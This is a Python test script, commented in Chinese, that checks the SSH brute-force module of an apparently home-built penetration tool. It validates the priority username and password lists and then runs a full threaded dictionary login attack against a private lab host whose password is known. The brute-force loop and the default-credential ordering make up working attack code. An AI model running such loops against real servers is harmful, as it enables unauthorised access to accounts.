#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""ssh Round 1 验证:数学正确性 + 端到端 smoke + 字典顺序对比"""
import sys, time
sys.path.insert(0, r"D:\Woniu\DarkHunter")
import brute.tools.mysql_utils  # noqa

import brute.ssh_brute as sb
from tools.ssh_tools import try_ssh_login
from tools.dict_loader import load_lines

# 数学正确性
assert len(sb.PRIORITY_USERS) == 8, f"期望 8 用户,实得 {len(sb.PRIORITY_USERS)}"
assert len(sb.PRIORITY_PASSES) == 12, f"期望 12 密码,实得 {len(sb.PRIORITY_PASSES)}"
# MySQL PRIORITY_USERS 是 8 条 SSH 是 8 条 (root, admin, test, mysql, oracle, postgres, ubuntu, centos) - 一致
# PRIORITY_PASSES 都是 12 条
print(f"  [+] PRIORITY_USERS = {len(sb.PRIORITY_USERS)} 条: {sb.PRIORITY_USERS}")
print(f"  [+] PRIORITY_PASSES = {len(sb.PRIORITY_PASSES)} 条: {sb.PRIORITY_PASSES}")

# 理论命中位置: root/woniusales (88.66 已知密码)
users = load_lines("sys_name.txt")
passwds = load_lines("passwd.txt")
ordered_users = list(sb.PRIORITY_USERS) + [u for u in users if u not in sb.PRIORITY_USERS]
ordered_passes = list(sb.PRIORITY_PASSES) + [p for p in passwds if p not in sb.PRIORITY_PASSES]

print(f"  [+] ordered_users ({len(ordered_users)}): {ordered_users}")
print(f"  [+] ordered_passes ({len(ordered_passes)}): {ordered_passes}")

# 找 root/woniusales 的理论位置
root_idx = ordered_users.index("root")
woniu_idx = ordered_passes.index("woniusales")
pos = root_idx * len(ordered_passes) + woniu_idx + 1
print(f"  [+] 理论 root/woniusales 位置 = {root_idx + 1} × {len(ordered_passes)} + {woniu_idx + 1} = {pos}")

# 端到端 smoke
HOST = "192.168.88.66"
PORT = 22
tasks = [(HOST, PORT, u, p, 10, 0) for u in ordered_users for p in ordered_passes]
total = len(tasks)

from concurrent.futures import ThreadPoolExecutor, as_completed

# 单 trial smoke
start = time.time()
denied = err = unrb = 0
found = []
with ThreadPoolExecutor(max_workers=10) as ex:
    futs = {ex.submit(try_ssh_login, *t): t for t in tasks}
    for f in as_completed(futs):
        r = f.result()
        if r.status.name == "DENIED": denied += 1
        elif r.status.name == "UNREACHABLE": unrb += 1
        elif r.status.name == "ERROR": err += 1
        elif r.status.name == "SUCCESS": found.append(r.password)
elapsed = time.time() - start
print(f"\n  端到端 smoke: {elapsed:.2f}s / {total} 任务 / req/s={total/elapsed:.1f} / D/U/E={denied}/{unrb}/{err} / found={len(found)} {found[:3]}")

# CLI --help
import subprocess
print(f"\n  --help (dispatch):")
r = subprocess.run(["python", "darkhunter.py", "brute", "ssh", "--help"],
                   capture_output=True, text=True, encoding="utf-8", env={"PYTHONIOENCODING": "utf-8", "PATH": r"C:\Python38;C:\Python38\Scripts;" + __import__("os").environ.get("PATH", "")}, cwd=r"D:\Woniu\DarkHunter", timeout=10)
print(f"    exit={r.returncode}, stderr_len={len(r.stderr)}")
print(f"  --help (直接运行):")
r = subprocess.run(["python", r"D:\Woniu\DarkHunter\brute\ssh_brute.py", "--help"],
                   capture_output=True, text=True, encoding="utf-8", env={"PYTHONIOENCODING": "utf-8", "PATH": r"C:\Python38;C:\Python38\Scripts;" + __import__("os").environ.get("PATH", "")}, cwd=r"D:\Woniu\DarkHunter", timeout=10)
print(f"    exit={r.returncode}, stdout_top={r.stdout.splitlines()[0] if r.stdout else 'EMPTY'}")

print("\n  Round 1 验证完成")